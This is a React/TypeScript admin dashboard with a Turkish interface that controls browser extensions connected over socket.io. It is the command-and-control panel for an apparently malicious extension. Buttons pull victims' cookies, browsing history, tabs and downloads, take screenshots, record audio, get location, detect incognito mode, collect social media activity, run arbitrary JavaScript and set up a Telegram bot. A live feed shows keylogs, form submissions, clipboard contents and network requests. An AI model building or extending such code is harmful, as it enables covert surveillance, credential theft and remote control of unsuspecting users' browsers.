import { useState, useEffect } from "react";
import { io, Socket } from "socket.io-client";
import { Button } from "@/components/ui/button";
import { Card, CardContent, CardHeader, CardTitle } from "@/components/ui/card";
import { Alert, AlertDescription } from "@/components/ui/alert";
import { Badge } from "@/components/ui/badge";
import { ScrollArea } from "@/components/ui/scroll-area";
import { Tabs, TabsContent, TabsList, TabsTrigger } from "@/components/ui/tabs";
import { 
  Monitor, 
  Globe, 
  History, 
  Cookie, 
  Download, 
  Camera, 
  Mic, 
  Command, 
  AlertTriangle,
  CheckCircle,
  XCircle,
  Loader2,
  FileText,
  MousePointer,
  Clipboard,
  Terminal,
  Network,
  MapPin,
  Lock,
  MessageSquare,
  Shield,
  EyeOff,
  Share2,
  Send,
  Eye,
  RefreshCw,
  Info
} from "lucide-react";

interface ExtensionData {
  extensionId: string;
  systemInfo: any;
  socketId: string;
  connectedAt: number;
}

interface BrowserData {
  type: string;
  extensionId: string;
  data: any;
  timestamp: number;
}

export default function ExtensionsAdmin() {
  const [socket, setSocket] = useState<Socket | null>(null);
  const [extensions, setExtensions] = useState<ExtensionData[]>([]);
  const [selectedExtension, setSelectedExtension] = useState<string | null>(null);
  const [browserData, setBrowserData] = useState<BrowserData[]>([]);
  const [commandResult, setCommandResult] = useState<string>("");

  useEffect(() => {
    // Connect to socket
    const newSocket = io({
      path: "/socket.io",
      query: { isAdmin: 'true' }
    });

    newSocket.on('connect', () => {
      console.log('Admin connected to extension control');
      newSocket.emit('join_admin');
      newSocket.emit('get_extensions');
    });

    newSocket.on('extensions_list', (data: ExtensionData[]) => {
      setExtensions(data);
    });

    newSocket.on('extension_connected', (data: ExtensionData) => {
      setExtensions(prev => [...prev, data]);
    });

    newSocket.on('extension_disconnected', ({ extensionId }: { extensionId: string }) => {
      setExtensions(prev => prev.filter(ext => ext.extensionId !== extensionId));
      if (selectedExtension === extensionId) {
        setSelectedExtension(null);
      }
    });

    newSocket.on('extension_data', (data: BrowserData) => {
      console.log('[ADMIN] Received extension data:', data);
      setBrowserData(prev => [data, ...prev].slice(0, 100)); // Keep last 100 items
      setCommandResult(JSON.stringify(data.data, null, 2)); // Also show in results tab
    });

    newSocket.on('command_result', (data: any) => {
      setCommandResult(JSON.stringify(data, null, 2));
    });

    setSocket(newSocket);

    return () => {
      newSocket.disconnect();
    };
  }, []);

  const sendCommand = (action: string, params: any = {}) => {
    if (!socket || !selectedExtension) {
      console.log('Cannot send command: socket or extension not selected');
      return;
    }

    const commandData = {
      targetExtensionId: selectedExtension,
      command: { action, ...params }
    };
    
    console.log('Sending command to extension:', commandData);
    socket.emit('send_extension_command', commandData);
  };

  const getDataIcon = (type: string) => {
    switch(type) {
      case 'history': return <History className="w-4 h-4" />;
      case 'cookies': return <Cookie className="w-4 h-4" />;
      case 'downloads': return <Download className="w-4 h-4" />;
      case 'screenshot': return <Camera className="w-4 h-4" />;
      case 'audio': return <Mic className="w-4 h-4" />;
      case 'tabs': return <Globe className="w-4 h-4" />;
      case 'form_submission': return <FileText className="w-4 h-4" />;
      case 'mouse_click': return <MousePointer className="w-4 h-4" />;
      case 'clipboard_data': return <Clipboard className="w-4 h-4" />;
      case 'console_log': return <Terminal className="w-4 h-4" />;
      case 'network_request': return <Network className="w-4 h-4" />;
      case 'key_log': return <Command className="w-4 h-4" />;
      default: return <Monitor className="w-4 h-4" />;
    }
  };

  return (
    <div className="container mx-auto p-4 max-w-7xl">
      <div className="mb-6">
        <h1 className="text-3xl font-bold flex items-center gap-2">
          <Monitor /> Chrome Extension Kontrol Paneli
        </h1>
        <p className="text-muted-foreground mt-2">
          Bağlı tarayıcı uzantılarını izleyin ve kontrol edin
        </p>
      </div>

      <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
        {/* Extensions List */}
        <Card>
          <CardHeader>
            <CardTitle className="flex items-center justify-between">
              Bağlı Uzantılar
              <Badge variant="secondary">{extensions.length}</Badge>
            </CardTitle>
          </CardHeader>
          <CardContent>
            {extensions.length === 0 ? (
              <Alert>
                <AlertTriangle className="h-4 w-4" />
                <AlertDescription>
                  Bağlı uzantı yok. Uzantıyı yükleyin ve etkinleştirin.
                </AlertDescription>
              </Alert>
            ) : (
              <div className="space-y-2">
                {extensions.map(ext => (
                  <div
                    key={ext.extensionId}
                    onClick={() => setSelectedExtension(ext.extensionId)}
                    className={`p-3 rounded-lg border cursor-pointer transition-colors ${
                      selectedExtension === ext.extensionId 
                        ? 'border-primary bg-primary/10' 
                        : 'border-border hover:bg-accent'
                    }`}
                  >
                    <div className="flex items-center justify-between">
                      <div className="flex items-center gap-2">
                        <CheckCircle className="w-4 h-4 text-green-500" />
                        <span className="font-mono text-sm">
                          {ext.extensionId.substring(0, 12)}...
                        </span>
                      </div>
                      <Badge variant="outline" className="text-xs">
                        {new Date(ext.connectedAt).toLocaleTimeString()}
                      </Badge>
                    </div>
                    {ext.systemInfo && (
                      <div className="mt-2 text-xs text-muted-foreground">
                        {ext.systemInfo.browser} | {ext.systemInfo.os}
                      </div>
                    )}
                  </div>
                ))}
              </div>
            )}
          </CardContent>
        </Card>

        {/* Control Panel */}
        <Card className="lg:col-span-2">
          <CardHeader>
            <CardTitle>Uzantı Kontrolü</CardTitle>
          </CardHeader>
          <CardContent>
            {!selectedExtension ? (
              <Alert>
                <AlertDescription>
                  Kontrolleri görmek için bir uzantı seçin
                </AlertDescription>
              </Alert>
            ) : (
              <Tabs defaultValue="commands">
                <TabsList className="grid w-full grid-cols-3">
                  <TabsTrigger value="commands">Komutlar</TabsTrigger>
                  <TabsTrigger value="data">Canlı Veri</TabsTrigger>
                  <TabsTrigger value="results">Sonuçlar</TabsTrigger>
                </TabsList>

                <TabsContent value="commands" className="space-y-4">
                  <div className="grid grid-cols-2 gap-3">
                    <Button 
                      onClick={() => sendCommand('get_tabs')}
                      className="flex items-center gap-2"
                    >
                      <Globe className="w-4 h-4" />
                      Sekmeleri Al
                    </Button>
                    <Button 
                      onClick={() => sendCommand('get_history')}
                      className="flex items-center gap-2"
                    >
                      <History className="w-4 h-4" />
                      Geçmişi Al
                    </Button>
                    <Button 
                      onClick={() => sendCommand('get_cookies')}
                      className="flex items-center gap-2"
                    >
                      <Cookie className="w-4 h-4" />
                      Çerezleri Al
                    </Button>
                    <Button 
                      onClick={() => sendCommand('get_downloads')}
                      className="flex items-center gap-2"
                    >
                      <Download className="w-4 h-4" />
                      İndirilenleri Al
                    </Button>
                    <Button 
                      onClick={() => sendCommand('screenshot')}
                      className="flex items-center gap-2"
                    >
                      <Camera className="w-4 h-4" />
                      Ekran Görüntüsü
                    </Button>
                    <Button 
                      onClick={() => sendCommand('start_recording')}
                      className="flex items-center gap-2"
                    >
                      <Mic className="w-4 h-4" />
                      Ses Kaydet
                    </Button>
                  </div>

                  <div className="space-y-3">
                    <div className="flex gap-2">
                      <input
                        type="text"
                        placeholder="Gidilecek URL..."
                        className="flex-1 px-3 py-2 border rounded-md"
                        id="navigate-url"
                      />
                      <Button onClick={() => {
                        const url = (document.getElementById('navigate-url') as HTMLInputElement)?.value;
                        if (url) sendCommand('navigate', { url });
                      }}>
                        Git
                      </Button>
                    </div>

                    <div className="flex gap-2">
                      <textarea
                        placeholder="Çalıştırılacak JavaScript kodu..."
                        className="flex-1 px-3 py-2 border rounded-md"
                        rows={3}
                        id="js-code"
                      />
                      <Button onClick={() => {
                        const code = (document.getElementById('js-code') as HTMLTextAreaElement)?.value;
                        if (code) sendCommand('execute_js', { code });
                      }}>
                        Çalıştır
                      </Button>
                    </div>
                  </div>

                  {/* Advanced Features */}
                  <div className="mt-6">
                    <h4 className="font-semibold mb-3">Gelişmiş Özellikler</h4>
                    <div className="grid grid-cols-2 md:grid-cols-3 gap-3">
                      <Button 
                        onClick={() => sendCommand('get_location')}
                        variant="outline"
                        className="flex items-center gap-2"
                      >
                        <MapPin className="w-4 h-4" />
                        Konum Al
                      </Button>

                      <Button 
                        onClick={() => sendCommand('check_incognito')}
                        variant="outline"
                        className="flex items-center gap-2"
                      >
                        <EyeOff className="w-4 h-4" />
                        Gizli Mod Kontrol
                      </Button>

                      <Button 
                        onClick={() => sendCommand('get_social_activity')}
                        variant="outline"
                        className="flex items-center gap-2"
                      >
                        <Share2 className="w-4 h-4" />
                        Sosyal Medya
                      </Button>

                      <Button 
                        onClick={() => {
                          const domain = prompt('Engellenecek site adresi:');
                          if (domain) sendCommand('block_site', { domain });
                        }}
                        variant="outline"
                        className="flex items-center gap-2"
                      >
                        <Shield className="w-4 h-4" />
                        Site Engelle
                      </Button>

                      <Button 
                        onClick={() => {
                          const domain = prompt('Engellemesi kaldırılacak site:');
                          if (domain) sendCommand('unblock_site', { domain });
                        }}
                        variant="outline"
                        className="flex items-center gap-2"
                      >
                        <Lock className="w-4 h-4" />
                        Engeli Kaldır
                      </Button>

                      <Button 
                        onClick={() => {
                          const token = prompt('Telegram Bot Token:');
                          const chatId = prompt('Telegram Chat ID:');
                          if (token && chatId) sendCommand('setup_telegram', { token, chatId });
                        }}
                        variant="outline"
                        className="flex items-center gap-2"
                      >
                        <Send className="w-4 h-4" />
                        Telegram Kur
                      </Button>
                    </div>
                  </div>
                </TabsContent>

                <TabsContent value="data">
                  <ScrollArea className="h-[400px]">
                    <div className="space-y-2">
                      {browserData
                        .filter(item => item.extensionId === selectedExtension)
                        .map((item, idx) => (
                          <div key={idx} className="p-3 border rounded-lg">
                            <div className="flex items-center justify-between mb-2">
                              <div className="flex items-center gap-2">
                                {getDataIcon(item.type)}
                                <Badge variant="outline">{item.type}</Badge>
                              </div>
                              <span className="text-xs text-muted-foreground">
                                {new Date(item.timestamp).toLocaleTimeString()}
                              </span>
                            </div>
                            <pre className="text-xs overflow-x-auto bg-muted p-2 rounded">
                              {JSON.stringify(item.data, null, 2)}
                            </pre>
                          </div>
                        ))}
                    </div>
                  </ScrollArea>
                </TabsContent>

                <TabsContent value="results">
                  <ScrollArea className="h-[400px]">
                    {commandResult ? (
                      <pre className="text-sm bg-muted p-4 rounded overflow-x-auto">
                        {commandResult}
                      </pre>
                    ) : (
                      <Alert>
                        <AlertDescription>
                          Komut sonuçları burada görünecek
                        </AlertDescription>
                      </Alert>
                    )}
                  </ScrollArea>
                </TabsContent>
              </Tabs>
            )}
          </CardContent>
        </Card>
      </div>

      {/* Activity Feed */}
      <Card className="mt-6">
        <CardHeader>
          <CardTitle>Recent Activity</CardTitle>
        </CardHeader>
        <CardContent>
          <ScrollArea className="h-[200px]">
            <div className="space-y-2">
              {browserData.slice(0, 20).map((item, idx) => (
                <div key={idx} className="flex items-center gap-3 text-sm">
                  {getDataIcon(item.type)}
                  <span className="font-mono text-xs">
                    {item.extensionId.substring(0, 8)}
                  </span>
                  <Badge variant="secondary" className="text-xs">
                    {item.type}
                  </Badge>
                  <span className="text-muted-foreground flex-1">
                    {typeof item.data === 'string' 
                      ? item.data.substring(0, 50) 
                      : JSON.stringify(item.data).substring(0, 50)}...
                  </span>
                  <span className="text-xs text-muted-foreground">
                    {new Date(item.timestamp).toLocaleTimeString()}
                  </span>
                </div>
              ))}
            </div>
          </ScrollArea>
        </CardContent>
      </Card>
    </div>
  );
}